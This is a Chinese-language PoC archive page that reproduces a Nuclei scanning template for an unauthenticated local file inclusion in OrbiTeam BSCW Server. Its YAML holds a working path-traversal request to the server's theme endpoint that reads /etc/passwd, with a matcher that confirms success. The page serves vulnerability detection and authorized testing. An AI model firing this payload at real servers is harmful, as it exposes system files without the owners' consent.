---
title: 'orbiteam-bscw-server-lfi: OrbiTeam BSCW Server - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: OrbiTeam BSCW Server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/orbiteam-bscw-server-lfi.yaml
biupoc_url: https://poc.biu.life/ti/FK7gQjBczrO3_YxDX5c7QRmNZHcKylhkR7_mRKXMu357ykXnxl_G26Ix_z0msrc51-PSdqwlINmBVCCoQ3ewAFGI7R44ghSAb0i3XBpV1PrT9VjnK3iC
references:
- https://sec-consult.com/vulnerability-lab/advisory/multiple-vulnerabilities-in-bscw-server/
- https://s4e.io/tools/orbiteam-bscw-server-local-file-inclusion
- https://cxsecurity.com/issue/WLB-2021120020
- https://www.redteam-pentesting.de/en/advisories/rt-sa-2014-003/
---

# orbiteam-bscw-server-lfi: OrbiTeam BSCW Server - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FK7gQjBczrO3_YxDX5c7QRmNZHcKylhkR7_mRKXMu357ykXnxl_G26Ix_z0msrc51-PSdqwlINmBVCCoQ3ewAFGI7R44ghSAb0i3XBpV1PrT9VjnK3iC) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OrbiTeam BSCW Server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OrbiTeam BSCW Server versions 5.0.x, 5.1.x, 5.2.4 and below, 7.3.x and below, and 7.4.3 and below are vulnerable to unauthenticated local file inclusion.

## PoC

```yaml
id: orbiteam-bscw-server-lfi

info:
  name: OrbiTeam BSCW Server - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: |
    OrbiTeam BSCW Server versions 5.0.x, 5.1.x, 5.2.4 and below, 7.3.x and below, and 7.4.3 and below are vulnerable to unauthenticated local file inclusion.
  reference:
    - https://packetstormsecurity.com/files/165156/OrbiTeam-BSCW-Server-XSS-LFI-User-Enumeration.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: bscw,orbiteam,lfi,unauth,packetstorm,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/pub/bscw.cgi/30?op=theme&style_name=../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100bf458f4423b5378cb9f3d9f5b3f0d41205d4cd352c9c18a83a3b4b3024ac069f02203052194675acc63418ea1a1bda0df990f84425955a056cfd74a05dc264104f0d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_orbiteam-bscw-server-lfi-orbiteam-bscw-server-local-file-inclusion.yaml`](../../pocs/2025/2025_orbiteam-bscw-server-lfi-orbiteam-bscw-server-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/orbiteam-bscw-server-lfi.yaml
- https://sec-consult.com/vulnerability-lab/advisory/multiple-vulnerabilities-in-bscw-server/
- https://s4e.io/tools/orbiteam-bscw-server-local-file-inclusion
- https://cxsecurity.com/issue/WLB-2021120020
- https://www.redteam-pentesting.de/en/advisories/rt-sa-2014-003/
